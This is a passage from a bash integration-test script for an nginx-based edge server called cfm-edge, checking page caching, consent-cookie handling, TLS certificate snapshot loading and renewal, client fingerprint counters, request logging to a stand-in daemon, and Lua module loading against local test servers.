                for h in $an_hosts; do an_n "$h" <"$R/an.old.$h" >>"$R/an.$h"; an_files "$h" >"$R/an.f.$h"; done
                sleep 0.3; for h in $an_hosts; do tail -n "+$((pg_lines + 1))" "$R/logs/access.log" | grep -aE " host=$h(try|old)?\.example\.com " | grep -oaE ' (method|uri|status|up|pass|mwhy|ucache|sch|xfp_out)=("[^"]*"|[^ ]*)' | paste -sd' ' | sed 's/  method=/\n method=/g' >"$R/an.l.$h"; done
                an_all="$(wc -l <"$R/an.anl")"; an_says="$(sc_seen | grep -o '"answers":{[^}]*}' || true)"; an_differ="$(tail -n "+$((an_err + 1))" "$R/logs/error.log" | grep -aE 'answer_differ|cfm_cache_answers|\[cfm_cache\]' | head -3 | cut -c1-300 || true)"
                rm -f "$R/conf/cfm-answers.conf"
            fi
            "$BIN" -p "$R/pgd/" -c "$R/pgd/nginx.conf" -s stop 2>/dev/null || true; rm -f "$pg_live"
            rm -f "$R/conf/cfm-middle.conf" "$R/conf/cfm-flow.conf" "$R/lib/edge-node.policy" "$R/lib/edge-tables.bin" "$R/lib/waf-excludes.policy"
        fi
        "$BIN" -p "$R/origin2/" -c "$R/origin2/nginx.conf" -s quit 2>/dev/null || true
        rm -f "$R/lib/lua/cfm_bridge_config.lua"
        [ ! -e "$R/bridge_config.before" ] || mv "$R/bridge_config.before" "$R/lib/lua/cfm_bridge_config.lua"
        "$BIN" -p "$R" -c "$R/conf/nginx.conf" -s reload; sleep 1.5
    else
        sed 's/^/        /' "$R/origin2/start.log"
        sc_lua="no origin"; sc_a=""; sc_ad=""; sc_own=""; sc_priv=""; sc_line=""; sc_in=""; sc_auth=""; sc_css=""; ws_got=""; ws_h2c=""; or_80=""; or_443=""; sc_b=x; sc_c=x; sc_st=""; sc_mark=0; sc_told=""; sc_one=""; sc_life=""; sc_turned=""; sc_old=""; sc_late=""; sc_trial=""; sc_tried=""; sc_viewed=""
    fi
    echo "  $(grep -o '"cache[a-z_]*":{.*' <<<"$sc_st" | head -c 600)"
    check "site cache: nothing comes from a copy with SITE_CACHE = 0 ($sc_lua)" test "$sc_lua" = site
    check "site cache: CFM's Lua sees cfm-edge's rules (native-stats)" \
        bash -c 'grep -o "\"cache_seen\":{.*" <<<"$1" | grep -q "\"native\":true"' _ "$sc_st"
    check "site cache: cfm-edge decides, and a page comes from its copy" test "$sc_a" = copy
    check "site cache: so does one that sets an ad's cookie, and the cookie is gone" test "$sc_ad/$sc_line" = copy/0
    check "site cache: never one that sets the site's own, nor a private one" test "$sc_own/$sc_priv" = site/site
    check "site cache: a page that sets the site's own is remembered ($sc_mark)" test "$sc_mark" -ge 1
    if grep -qE '^[[:space:]]*cfm_cache_hide_consent[[:space:]]+on;' "$R/conf/nginx.conf"; then
        check "site cache: a copy for who answered a consent banner, and the site was not told ($sc_told)" test "$sc_told" = 'copy/[a=1]'
    else
        check "site cache: who answered a consent banner passes by the cache ($sc_told)" test "$sc_told" = 'site/[a=1; cmplz_marketing=allow]'
    fi
    if grep -qE '^[[:space:]]*cfm_cache_hide_consent[[:space:]]+on;' "$R/conf/nginx.conf"; then # (what hides the one hides the other)
        check "site cache: a product page is stored where \"recently viewed\" is ignored, and has nobody's list ($sc_viewed)" \
            test "$sc_viewed" = 'site/copy/[a=1]/0/site'
    fi
    check "site cache: nor for a visitor who is logged in, or has a password" test "$sc_in/$sc_auth" = site/site
    check "site cache: a static file does" test "$sc_css" = copy
    pg_says="$(grep -o '"cache_pages":{[^}]*}' <<<"$sc_st" || true)"; pg_lua="$R/lib/lua/cfm_cache.lua"
    pg_tiers="$(grep '^local MICRO_BUCKETS *=' "$pg_lua" | sed 's/--.*//' | grep -oE '[0-9]+' | paste -sd, || true)"; pg_mark="$(sed -n 's/^local MICRO_KEY_MARK = "\([^"]*\)".*/\1/p' "$pg_lua")"
    check "pages by cfm-edge: the locations and the key are those of CFM's Lua (${pg_says:-nothing said}; $pg_tiers, $pg_mark)" \
        bash -c '[ -n "$2" ] && [ -n "$3" ] && grep -qF "\"tiers\":[$2]" <<<"$1" && grep -qF "\"key_mark\":\"$3\"" <<<"$1" && grep -q "\"ready\":true" <<<"$1"' _ "$pg_says" "$pg_tiers" "$pg_mark"
    if [ "${pg_all:-0}" -gt 0 ]; then
        check "pages by cfm-edge from the first step to the last: every answer is the one cfm.lua's site has ($pg_all requests, $(grep -c 'X-CFM-Action\|x-cfm-action' "$R/pg.nat" || true) with an action)" \
            bash -c '[ "$(cat "$1")" = "$(cat "$2")" ] && [ "$(wc -l <"$1")" = 48 ] && grep ANOTHER "$1" | grep -qE "(^|[|])= answer1([|]|$)"' _ "$R/pg.lua" "$R/pg.nat"
        paste -d'\n' "$R/pg.lua" "$R/pg.nat" | awk 'NR % 2 { l = $0; next } l != $0 && n++ < 6 { print "        Lua      " substr(l, 1, 400) "\n        cfm-edge " substr($0, 1, 400) }'
        check "pages by cfm-edge: the log has the same of them ($(wc -l <"$R/pg.llua") lines)" bash -c '[ "$(cat "$1")" = "$(cat "$2")" ] && [ "$(wc -l <"$1")" -ge 47 ] && [ "$(grep -c "mwhy=\"uncacheable:" "$1")" -ge 7 ]' _ "$R/pg.llua" "$R/pg.lnat"
        paste -d'\n' "$R/pg.llua" "$R/pg.lnat" | awk 'NR % 2 { l = $0; next } l != $0 && n++ < 6 { print "        Lua      " substr(l, 1, 400) "\n        cfm-edge " substr($0, 1, 400) }'
        check "pages by cfm-edge: it did them itself ($pg_page asked of the cache, $pg_left left)" test "$pg_page" -ge 15 -a "$pg_left" = 0
    elif grep -qE '^[[:space:]]*cfm_node[[:space:]]' "$R/conf/nginx.conf"; then bad "pages by cfm-edge: not tried"; fi
    if [ -n "${an_all:-}" ]; then
        an_show() { paste -d'\n' "$1" "$2" | awk 'NR % 2 { l = $0; next } l != $0 && n++ < 6 { print "        Lua      " substr(l, 1, 400) "\n        '"$3"' " substr($0, 1, 400) }'; }
        for h in anc ann anm; do
            case $h in anc) an_is="compared" ;; ann) an_is="by cfm-edge" ;; anm) an_is="by cfm-edge, as the request" ;; esac
            check "the answers, $an_is: every header is the one that CFM's Lua gives ($an_all answers, $(grep -c 'X-CFM-Cache: observe\|x-cfm-cache: observe' "$R/an.$h" || true) with the header that shows it)" \
                bash -c '[ "$(cat "$1")" = "$(cat "$2")" ] && [ "$(wc -l <"$1")" = 71 ] && [ "$(grep -ciE "x-cfm-cache: observe" "$1")" = 10 ] && grep -q "^old 3 /asleep .*answer1" "$1"' _ "$R/an.anl" "$R/an.$h"
            an_show "$R/an.anl" "$R/an.$h" "$h     "
            check "the answers, $an_is: what is stored is the same, byte for byte but for the date ($(wc -l <"$R/an.f.$h") copies)" \
                bash -c '[ "$(cat "$1")" = "$(cat "$2")" ] && [ "$(wc -l <"$1")" -ge 8 ] && ! grep -qE "PHPSESSID|cfm_clearance" "$1" "$2"' _ "$R/an.f.anl" "$R/an.f.$h"
            an_show "$R/an.f.anl" "$R/an.f.$h" "$h     "
            check "the answers, $an_is: the log's lines too ($(wc -l <"$R/an.l.$h"))" bash -c '[ "$(cat "$1")" = "$(cat "$2")" ] && [ "$(wc -l <"$1")" -ge 60 ]' _ "$R/an.l.anl" "$R/an.l.$h"
            an_show "$R/an.l.anl" "$R/an.l.$h" "$h     "
        done
        an_c() { grep -oE "\"$1\":[0-9]+" <<<"$an_says" | cut -d: -f2 || true; }
        check "the answers: cfm-edge had them, compared and by itself (${an_says:-nothing said})" \
            test "$(an_c same)" -ge 20 -a "$(an_c storable)" -ge 10 -a "$(an_c kept_out)" -ge 10 -a "$(an_c copies)" -ge 10 -a "$(an_c trials)" -ge 4 -a "$(an_c looks)" -ge 18
        check "the answers: no difference, no fault, none that nothing could be said of (${an_differ:-nothing in the log})" test "$(an_c differ)$(an_c failed)$(an_c none)" = 000 -a -z "$an_differ"
    elif grep -qE '^[[:space:]]*map \$host \$cfm_cache_answers ' "$R/conf/nginx.conf"; then bad "the answers: not tried"; fi
    # (the sites of an address belong to different people: no connection serves two requests)
    for p in 80 443; do
        [ "$p" = 80 ] && said="$or_80" || said="$or_443"
        check "each request to a site has a connection of its own, on port $p ($(tr '\n' ' ' <<<"$said"))" \
            bash -c '[ "$(grep -cE "^$2:[0-9]+:1 (example.com|other.example)$" <<<"$1")" = 4 ] && [ "$(cut -d: -f2 <<<"$1" | sort -u | wc -l)" = 4 ]' _ "$said" "$p"
    done
    if grep -q 'cfm_ws_upgrade' "$R/conf/nginx.conf"; then
        ws_one='HTTP/1.1 101 Switching Protocols|Upgrade: websocket|through the tunnel|'
        check "a WebSocket goes through, on 80 and 443 (${ws_got})" test "$ws_got" = "$ws_one $ws_one"
        ws_no='HTTP/1.1 200 OK|no handshake: -/-|'
        check "an Upgrade: h2c does not reach the origin (${ws_h2c})" test "$ws_h2c" = "$ws_no $ws_no"
    else
        echo "  note: CFM's config passes no WebSocket on (an older CFM): not tried"
    fi
    check "site cache: a purge is there within a second and a half" bash -c '[ -n "$1" ] && [ -n "$2" ] && [ "$1" != "$2" ]' _ "$sc_b" "$sc_c"
    check "site cache: a purge of /shop/* takes that and nothing else ($sc_one)" test "$sc_one" = gone/kept
    check "site cache: a page is good for its site's 7 s ($sc_life)" test "$sc_life" = kept/gone
    check "site cache: an old copy at once, the new page behind it ($sc_old)" test "$sc_old" = kept/new
    check "site cache: but no page that sets a cookie now is stored behind one ($sc_late)" test "$sc_late" = kept/site
    check "site cache: the old copy of a page that sets a cookie now is gone ($sc_turned)" test "$sc_turned" = site/1/0
    check "site cache: on trial nothing comes from a copy or is stored, and the answer is whole ($sc_trial)" test "$sc_trial" = site/site/site/1/none
    if grep -qE 'cfm_micro_trial|trial_answer' "$R/lib/lua/cfm_cache.lua"; then # (a CFM from before 2026-12-30 does not ask about the answer)
        check "site cache: a trial says what each would have been ($sc_tried)" \
            test "$sc_tried" = '2mwhy="auth:PHPSESSID" 3mwhy="trial" 2mwhy="uncacheable:setcookie:PHPSESSID" '
    fi
    rm -f "$R/lib/lua/cfm_bridge_token.lua"
fi

# One real pair, the daemon's snapshot with it, and TLS handshakes: for the
# certificate store's checks below.
certs_pair() {
    openssl req -x509 -newkey rsa:2048 -nodes -days 2 -subj "/CN=example.com" \
        -addext "subjectAltName=DNS:example.com,DNS:*.example.com" \
        -keyout "$R/pair.key" -out "$R/pair.crt" >/dev/null 2>&1
}
# the PEMs as JSON strings (the test images have no python): base64
# armour has no quote or backslash, so newlines are all to escape
pem_json() { awk 'BEGIN{ORS=""} {print $0 "\\n"}' "$1"; }
# an exact name and a wildcard, one pair
write_dump() {
    local c k
    c="$(pem_json "$R/pair.crt")"; k="$(pem_json "$R/pair.key")"
    printf '{"version":"cfm-conf-pair","complete":true,"exact":[{"host":"example.com","cert_pem":"%s","key_pem":"%s","fingerprint":"x"}],"wild":[{"suffix":"example.com","cert_pem":"%s","key_pem":"%s","fingerprint":"x"}]}\n' \
        "$c" "$k" "$c" "$k" >"$R/lib/sslcollector/dump.json.tmp"
    chown 0:0 "$R/lib/sslcollector/dump.json.tmp"; chmod 0644 "$R/lib/sslcollector/dump.json.tmp"
    mv -f "$R/lib/sslcollector/dump.json.tmp" "$R/lib/sslcollector/dump.json"
}
shake() {  # $1 SNI, $2 count: the fingerprints served
    for _ in $(seq 1 "$2"); do
        echo | timeout 3 openssl s_client -connect 127.0.0.1:9043 -servername "$1" 2>/dev/null \
            | openssl x509 -noout -fingerprint -sha256 2>/dev/null || true
    done
}
# has a QUIC client (openssl 3.2 or later)
has_quic() { [[ "$(openssl version)" =~ ^OpenSSL\ 3\.([0-9]+) ]] && [ "${BASH_REMATCH[1]}" -ge 2 ]; }
# The ClientHello's fingerprints (cfm_fp, NATIVE-FP.md): CFM's Lua counts the
# connections with one and without, by their first request (by 16 per worker),
# read as edge_health's native-fp does. A CFM checkout without the count fails
# here: it is older than this edge.
if [ "$NGX_CFM" = 1 ]; then
    fp_tok="$(head -c 32 /dev/urandom | od -An -tx1 | tr -d ' \n')"
    printf 'return "%s"\n' "$fp_tok" >"$R/lib/lua/cfm_bridge_token.lua"; chmod a+r "$R/lib/lua/cfm_bridge_token.lua"
    # fp_st: all of it. fp_con: the connections' counts, without the tuple's
    fp_ask() { fp_st="$(curl -s -m 5 -H "X-CFM-Token: $fp_tok" http://127.0.0.1:9080/cfm-admin/native-stats | grep -o '"fp_seen":{[^{}]*\({[^{}]*}[^{}]*\)*}' || true)"; fp_con="$(sed 's/"tuple":{[^}]*}//' <<<"$fp_st")"; }
    fp_pan="$(curl -sk --max-time 5 --http1.1 https://127.0.0.1:12083/ || true)"
    check "native fingerprints: the panel ports have the edge's, which CFM's readers get (${fp_pan:-no answer})" \
        grep -qE '^(t1[23]i[0-9]{4}h1_[0-9a-f]{12}_[0-9a-f]{12}) \1$' <<<"$fp_pan"
    fp_h3=""; [[ "$(curl -V)" =~ HTTP3 ]] && fp_h3=1
    fp_get3() { curl -sk --http3-only -o /dev/null --max-time 5 --resolve example.com:9043:127.0.0.1 "https://example.com:9043/${1:-}" || true; }
    for _ in $(seq 1 12); do
        for i in $(seq 1 24); do
            case $((i % 4)) in 0) v=(--http1.1) ;; 1) v=(--tls-max 1.2) ;; *) v=(--http2) ;; esac
            curl -sk -o /dev/null --max-time 5 "${v[@]}" --resolve example.com:9043:127.0.0.1 https://example.com:9043/ || true
        done
        [ -z "$fp_h3" ] || fp_get3
        fp_ask
        grep -q '"seen":[1-9]' <<<"$fp_con" && break
    done
    # a path past the 64k of the config: refused before the request has a protocol
    [ -z "$fp_h3" ] || { fp_get3 "$(head -c 100000 /dev/zero | tr '\0' x)"; fp_ask; }
    echo "  fp    ${fp_st:-no fp_seen}"
    check "native fingerprints: seen by CFM's Lua" grep -q '"seen":[1-9]' <<<"$fp_con"
    check "native fingerprints: the panel ports counted" grep -q '"panel":1[,}]' <<<"$fp_con"
    check "native fingerprints: no connection without" \
        bash -c 'for k in none panel_none q_none; do grep -q "\"$k\":0[,}]" <<<"$1" || exit 1; done' _ "$fp_con"
    # The tls_fp tuple ($cfm_tls_tuple), which CFM's Lua reads and counts, here by
    # the listener above: the client is the node itself, which the web's policies
    # skip. A worker counts 16 at once
    fp_tup="$(curl -sk --max-time 5 --http1.1 -H 'X-CFM-TLS: 1|mine' https://127.0.0.1:12083/__cfm_verify || true)"
    check "native tls_fp tuple: the header CFM sends its daemon (${fp_tup:0:60})" \
        grep -qE '^1\|TLSv1\.3\|TLS_[A-Za-z0-9_:-]+\|[A-Za-z0-9_:-]+\|[a-z0-9/.]*\|HTTP/1\.1\|\.\|t13i' <<<"$fp_tup"
    for _ in $(seq 1 12); do
        for i in $(seq 1 24); do
            curl -sk -o /dev/null --max-time 5 --http1.1 https://127.0.0.1:12083/__cfm_verify || true
        done
        fp_ask
        grep -q '"panel_seen":[1-9]' <<<"$fp_st" && break
    done
    check "native tls_fp tuple: read by CFM's Lua, never missing (${fp_st:-no fp_seen})" \
        bash -c 't="$(grep -o "\"tuple\":{[^}]*}" <<<"$1")"
                 for k in none none_at panel_none; do grep -q "\"$k\":0[,}]" <<<"$t" || exit 1; done
                 grep -q "\"panel_seen\":[1-9]" <<<"$t"' _ "$fp_st"
    if [ -n "$fp_h3" ]; then
        check "native fingerprints: HTTP/3's qtp too" grep -q '"q_seen":[1-9]' <<<"$fp_st"
    else
        echo "  skip  HTTP/3's qtp (this curl has no HTTP/3)"
    fi
    rm -f "$R/lib/lua/cfm_bridge_token.lua"
fi
quic10() {  # $1 the fingerprint wanted: how many of 10 QUIC handshakes got it
    local f q=0
    for _ in $(seq 1 10); do
        f="$(timeout 5 openssl s_client -quic -alpn h3 -connect 127.0.0.1:9043 -servername example.com </dev/null 2>/dev/null | openssl x509 -noout -fingerprint -sha256 2>/dev/null || true)"
        [ "$f" = "$1" ] && q=$((q + 1))
    done
    echo "$q"
}
# /__ssl_debug's status on http and https, the body of the last in $R/dbg4c
dbg_code() { curl -sk -o "$R/dbg4c" -w '%{http_code}' -m 5 "$1/__ssl_debug" || true; }
dbg_both() { echo "$(dbg_code http://127.0.0.1:9080) $(dbg_code https://127.0.0.1:9043)"; }

# Phase 4c step B: CFM's configuration as it ships, the store answering alone.
# This edge started with nothing for it to load, as a new node does.
if [ "$NGX_CFM" = 1 ] && [ "$CERTS_SHIPPED" = 1 ]; then
    self="$(openssl x509 -in "$(sed -n 's/^[[:space:]]*ssl_certificate[[:space:]]\{1,\}\([^;]*\);.*/\1/p' "$R/conf/nginx.conf" | head -1)" -noout -fingerprint -sha256)"
    check "4c: no Lua certificate store in CFM's configuration" \
        bash -c "! grep -rhE '^[^#]*(ssl_certificate_by_lua|sslcollector\"|sslcache)' '$R/conf'"
    a="$(dbg_both)"
    check "4c: a new node, nothing to load yet: /__ssl_debug says 503 on http and https ($a)" test "$a" = "503 503"
    check "4c: and why" bash -c "grep -qx 'native_own=empty' '$R/dbg4c' && grep -qx 'probe_503=1' '$R/dbg4c' && grep -qx 'ready=0' '$R/dbg4c'"
    n="$(shake example.com 5 | grep -cxF "$self" || true)"
    check "4c: the handshake completes meanwhile, with the server's own certificate ($n/5)" test "$n" = 5
    mkdir -p "$R/lib/sslcollector"
    chown 0:0 "$R/lib/sslcollector"; chmod 0755 "$R/lib/sslcollector"
    certs_pair
    want="$(openssl x509 -in "$R/pair.crt" -noout -fingerprint -sha256)"
    write_dump
    for _ in $(seq 1 60); do a="$(dbg_both)"; [ "$a" = "200 200" ] && break; sleep 0.5; done
    check "4c: the first snapshot is there: 200 with no reload ($a)" test "$a" = "200 200"
    check "4c: ready, the snapshot's version, native_own=on" bash -c \
        "grep -qx 'ready=1' '$R/dbg4c' && grep -qx 'version=cfm-conf-pair' '$R/dbg4c' && grep -qx 'native_own=on' '$R/dbg4c'"
    served() {  # $1 when
        local n
        n="$( (shake example.com 60; shake www.example.com 60) | grep -cxF "$want" || true)"
        check "4c: $1: every handshake got the snapshot's certificate, exact and wildcard ($n/120)" test "$n" = 120
        n="$(shake nope.invalid 20 | grep -cxF "$self" || true)"
        check "4c: $1: a name the store lacks gets the server's own certificate ($n/20)" test "$n" = 20
        if has_quic; then
            n="$(quic10 "$want")"
            check "4c: $1: QUIC handshakes got the snapshot's certificate ($n/10)" test "$n" = 10
        else
            echo "  note: this openssl has no QUIC client: 4c over QUIC not tried"
        fi
    }
    served "loaded while running"
    # a renewal: another pair is served, with no reload
    old="$want"
    certs_pair
    want="$(openssl x509 -in "$R/pair.crt" -noout -fingerprint -sha256)"
    write_dump
    for _ in $(seq 1 40); do [ "$(shake example.com 1)" = "$want" ] && break; sleep 0.5; done
    sleep 1
    check "4c: the renewal is another certificate" test "$old" != "$want"
    served "after a renewal"
    # a file it cannot take: the store is behind it and still serves
    cp -p "$R/lib/sslcollector/dump.json" "$R/dump.keep"
    echo '{"version":' >"$R/lib/sslcollector/dump.json"
    sleep 7
    a="$(dbg_both)"
    n="$(shake example.com 20 | grep -cxF "$want" || true)"
    check "4c: a damaged snapshot: still 200, still serving ($a, $n/20)" test "$a $n" = "200 200 20"
    cp -p "$R/dump.keep" "$R/lib/sslcollector/dump.json"
    # the breaker, the empty store and the refusals of this start are said in
    # the log; from here on nothing of the kind may be
    sed -i '/own=on: the store cannot serve this node: the store is empty/d' "$R/logs/error.log"
    "$BIN" -p "$R" -c "$R/conf/nginx.conf" -s stop
    for _ in $(seq 1 100); do pgrep -f "master process.*$R/conf/nginx.conf" >/dev/null || break; sleep 0.1; done
    "$BIN" -p "$R" -c "$R/conf/nginx.conf"
    served "from the first handshake after a restart"
    check "4c: nothing refused, no worker lost, the breaker shut" \
        bash -c "! grep -aqE 'cfm_certs_callback: (OFF|a worker died|OpenSSL refuses|a pair does not|own=on: the store cannot)' '$R'/logs/error.log"
fi

# The line of each request (cfm_log, NATIVE-LOG.md), through CFM's real configuration, to a listener that stands in for the daemon: a second
# edge whose Lua writes down what comes. It is not there at first: until then every line of this run found no daemon.
# A CFM from before the directive still sends its lines from Lua: skipped, and said.
if [ "$NGX_CFM" = 1 ] && grep -qE "^[[:space:]]*cfm_log[[:space:]]+$R/spare/ingest\.sock;" "$R/conf/nginx.conf"; then
    log_tok="$(head -c 32 /dev/urandom | od -An -tx1 | tr -d ' \n')"
    printf 'return "%s"\n' "$log_tok" >"$R/lib/lua/cfm_bridge_token.lua"; chmod a+r "$R/lib/lua/cfm_bridge_token.lua"
    mkdir -p "$R/spare" "$R/daemon/logs"; chmod 0777 "$R/spare" "$R/daemon"
    cat >"$R/daemon/nginx.conf" <<EOF
user nobody $NOBODY_GROUP;
worker_processes 1;
pid $R/daemon/nginx.pid;
error_log $R/daemon/logs/error.log;
events {}
http {
    access_log off;
    init_worker_by_lua_block {
        local ffi = require "ffi"
        ffi.cdef[[ int socket(int, int, int); int bind(int, const void *, unsigned); int listen(int, int); int unlink(const char *);
                   int accept4(int, void *, void *, int); long read(int, void *, size_t); ]]
        local path, C = "$R/spare/ingest.sock", ffi.C
        C.unlink(path)
        local fd = C.socket(1, 2049, 0)
        assert(C.bind(fd, ffi.new("struct { unsigned short f; char p[108]; }", 1, path), 2 + #path + 1) == 0)
        assert(C.listen(fd, 100) == 0)
        local buf, conns, out = ffi.new("char[65536]"), {}, assert(io.open("$R/daemon/lines", "a"))
        ngx.timer.every(0.02, function()
            local c = C.accept4(fd, nil, nil, 2048)
            while c >= 0 do conns[#conns + 1] = { c, "" } c = C.accept4(fd, nil, nil, 2048) end
            for _, c in ipairs(conns) do
                local n = tonumber(C.read(c[1], buf, 65536))
                while n > 0 do
                    c[2] = c[2] .. ffi.string(buf, n)
                    n = tonumber(C.read(c[1], buf, 65536))
                end
                local whole = c[2]:match("^.*\n")
                if whole then out:write(whole) out:flush() c[2] = c[2]:sub(#whole + 1) end
            end
        end)
    }
}
EOF
    "$BIN" -p "$R" -c "$R/conf/nginx.conf" -s reload; sleep 1.5
    log_of() { curl -sk -o /dev/null --max-time 20 --resolve example.com:9043:127.0.0.1 -H 'Accept-Language: el-GR' -H 'Cookie: a=1; b=2' "$@" || true; }
    log_n() { grep -aEc "$1" "$R/daemon/lines" || true; }
    log_ask() { curl -s -m 5 -H "X-CFM-Token: $log_tok" http://127.0.0.1:9080/cfm-admin/native-stats | grep -o '"log":{[^{}]*\({[^{}]*}[^{}]*\)*}' || true; }
    # (the reloads before this ended workers whose lines nobody had taken: they count as lost)
    log_lost() { grep -oE '"(dropped|failed)":[0-9]+' <<<"$1" | sort | tr '\n' ' '; }
    log_was="$(log_ask)"
    log_before="$(log_of --http1.1 'https://example.com:9043/?waits=[1-50]'; sleep 0.3; test -e "$R/daemon/lines" && echo there || echo none)"
    "$BIN" -p "$R/daemon" -c "$R/daemon/nginx.conf"
    for v in --http1.1 --http2; do
        log_of "$v" 'https://example.com:9043/?log=[1-600]'
        log_of "$v" -d 'log=me&pwd=it' https://example.com:9043/wp-login.php
        log_of "$v" -d 'email=a&action=wpforms_submit' 'https://example.com:9043/wp-admin/admin-ajax.php?x=1'
        log_of "$v" -F your-email=a -F your-message=b https://example.com:9043/contact/
        log_of "$v" -H 'Content-Type: application/json' -d '{"email":"a"}' https://example.com:9043/my-account/
        log_of "$v" -A $'a\tb' -e $'c\td' 'https://example.com:9043/%CE%B5?a=%zz'
        curl -sk -o /dev/null --max-time 5 "$v" https://127.0.0.1:12083/panel || true
    done
    printf 'GET /refused HTTP/1.1\r\nHost: example.com\r\nHost: example.com\r\n\r\n' | timeout 3 bash -c 'exec 3<>/dev/tcp/127.0.0.1/9080; cat >&3; cat <&3' >/dev/null || true
    for _ in $(seq 1 50); do [ "$(log_n $'\t/refused\t')" = 1 ] && [ "$(log_n $'\t/panel\t')" = 2 ] && break; sleep 0.1; done
    sleep 0.3
    log_st="$(log_ask)"
    echo "  log   ${log_st:-no status}"
    check "the log line: those that waited for the daemon came ($log_before, $(log_n $'\t/\\?waits='))" test "$log_before $(log_n $'\t/\\?waits=')" = "none 50"
    check "the log line: one of every request ($(log_n $'\t/\\?log='))" test "$(log_n $'\t/\\?log=')" = 1200
    check "the log line: none twice" test "$(grep -aoE $'\t/\\?(log|waits)=[0-9]+\tHTTP/[0-9.]+' "$R/daemon/lines" | sort | uniq -d | wc -l)" = 0
    check "the log line: a login's" test "$(log_n $'\t/wp-login\\.php\t.*\tWP_LOGIN;li=0;')" = 2
    check "the log line: a form's, by its fields" test "$(log_n $'\tb=1;ac=0;aj=0;j=0;f=your-email,your-message\t') $(log_n $'HTTP/1.1\t.*;aa=wpforms_submit;f=email\t')" = "2 1"
    check "the log line: the readings are JSON of their own shape" \
        test "$(grep -aE $'\t/\\?log=' "$R/daemon/lines" | grep -avcE $'\t-\t-\t\{"[a-z0-9":{},_./-]+\}$' || true)" = 0
    check "the log line: the panel ports' and a refused request's" test "$(log_n $'\t/panel\t') $(log_n $'\t/refused\tHTTP/1.1\t400\t')" = "2 1"
    check "the log line: all sent, none lost ($(log_lost "$log_st"))" \
        test "$(grep -c '"state":"on"' <<<"$log_st") $(log_lost "$log_st")" = "1 $(log_lost "$log_was")"
    check "the log line: no warning for a variable that a request does not have" bash -c "! grep -aE 'uninitialized \"cfm_(micro_why|upstream|middle)\"' '$R'/logs/error.log | grep -v ' while sending ' | head -3 | grep ."
    "$BIN" -p "$R/daemon" -c "$R/daemon/nginx.conf" -s stop || true
    rm -f "$R/lib/lua/cfm_bridge_token.lua"
elif [ "$NGX_CFM" = 1 ]; then
    grep -q 'log-cfm' "$R/conf/nginx.conf" || bad "CFM's config sends the daemon no line of a request, neither by cfm_log nor by its Lua"
    echo "  skip  the log line (this CFM's Lua sends it)"
fi

# By a word in the binary CFM's packages know a cfm-edge that is too old for their configuration, and then put none in place. One that goes from here by mistake
# would leave every node with its old one (2027-01-02, a function that nobody asked any more; found before it shipped).
words="$(cat "$CFM/scripts/install-edge.sh" "$CFM/scripts/package-proxy-config-deploy.sh" | sed -nE "s/.*grep -qaF (\"([^\"]+)\"|'([^']+)'|([^ \"']+)) \"[$](EDGE_BIN|pe_bin)\".*/\\2\\3\\4/p" | sort -u)"
lost="$(while IFS= read -r w; do [ -z "$w" ] || grep -qaF -- "$w" "$BIN" || echo "$w"; done <<<"$words")"
if [ -n "$words" ] && [ -z "$lost" ]; then ok "the binary has every word by which CFM's packages know it ($(wc -l <<<"$words"))"; else bad "CFM's packages would take this cfm-edge for too old: [$lost] is not in the binary"; fi

# Every CFM module, required inside a real nginx (same lua_package_path shape).
# Only ENTRY scripts may fail at require time (they run request logic at load:
# cfm.lua & co, named by a *_by_lua_file in the config, plus the panel ones the
# daemon wires up). Any other module must load cleanly: a module that raises at
# load (an OpenResty-only API, say) is BROKEN even though it compiles.
scripts=" cfm cfm_panel cfm_panel_tunnel $(grep -oE '_by_lua_file[[:space:]]+[^;[:space:]]+' "$R/conf/nginx.conf" | sed -E 's#.*/##; s#\.lua$##' | sort -u | tr '\n' ' ')"
lua_scripts="$(for x in $scripts; do printf '["%s"]=true,' "$x"; done)"
mods=""
for f in "$R"/lib/lua/*.lua; do m="$(basename "$f" .lua)"; mods="$mods\"$m\","; done
cat >"$R/req/nginx.conf" <<EOF
user nobody $NOBODY_GROUP;
worker_processes 1;
error_log $R/req/logs/error.log warn;
pid $R/req/logs/nginx.pid;
events { worker_connections 64; }
http {
    access_log off;
    lua_package_path '$R/lib/lua/?.lua;;';
    $(grep -E '^\s*lua_shared_dict\s' "$R/conf/nginx.conf" | sort -u | tr '\n' ' ')
    server {
        listen 127.0.0.1:9097;
        location = /req {
            default_type text/plain;
            content_by_lua_block {
                -- Entry SCRIPTS (cfm.lua, cfm_panel.lua, ...) run request logic at
                -- load; for them only "it compiled and its requires resolved"
                -- matters, so a runtime error after loadfile is reported apart.
                local out = {}
                local scripts = { $lua_scripts }
                for _, m in ipairs({${mods%,}}) do
                    local ok, err = pcall(require, m)
                    if ok then
                        out[#out+1] = "ok " .. m
                    elseif tostring(err):find("module '[^']+' not found") then
                        out[#out+1] = "MISSING " .. m .. ": " .. tostring(err):match("module '[^']+' not found")
                    elseif scripts[m] then
                        local chunk, cerr = loadfile("$R/lib/lua/" .. m .. ".lua")
                        out[#out+1] = (chunk and "script " or "BROKEN ") .. m .. (chunk and "" or (": " .. tostring(cerr)))
                    else
                        out[#out+1] = "BROKEN " .. m .. ": " .. tostring(err):gsub("\n.*", "")
                    end
                end
                ngx.say(table.concat(out, "\n"))
            }
        }
    }
}
EOF
"$BIN" -p "$R/req" -c "$R/req/nginx.conf"
for _ in $(seq 1 50); do [ -s "$R/req/logs/nginx.pid" ] && break; sleep 0.1; done
res="$(curl -fsS http://127.0.0.1:9097/req || true)"
echo "$res" | sed 's/^/  lua   /'
check "every CFM Lua module resolves its requires" bash -c "! grep -qE '^(MISSING|BROKEN)' <<<'$res'"
check "the module list is not empty" bash -c "grep -q '^ok cfm_waf' <<<'$res'"

# Load errors are what this test exists for; runtime errors from the missing
# daemon (connect() to /run/cfm/*.sock) are expected and listed separately.
# worker_rlimit_nofile needs a hard limit this environment may not have (a
# container / sandbox); that alert is the host's, not the edge's, so it is
# skipped ONLY when the hard limit really is below what CFM asks for.
want_nofile="$(grep -oE '^\s*worker_rlimit_nofile\s+[0-9]+' "$R/conf/nginx.conf" | grep -oE '[0-9]+' | head -1 || true)"
nofile_skip='^$'
if [ -n "$want_nofile" ] && [ "$(ulimit -Hn)" != unlimited ] && [ "$(ulimit -Hn)" -lt "$want_nofile" ]; then
    nofile_skip='setrlimit\(RLIMIT_NOFILE'
    echo "  note  hard nofile here is $(ulimit -Hn) < worker_rlimit_nofile $want_nofile: its setrlimit alert is skipped"
fi
# Known and expected: lua-resty-http's optional mTLS support warns that
# lua-resty-openssl is absent (same on OpenResty nodes, whose install script
# does not add it either; CFM uses no upstream client certs).
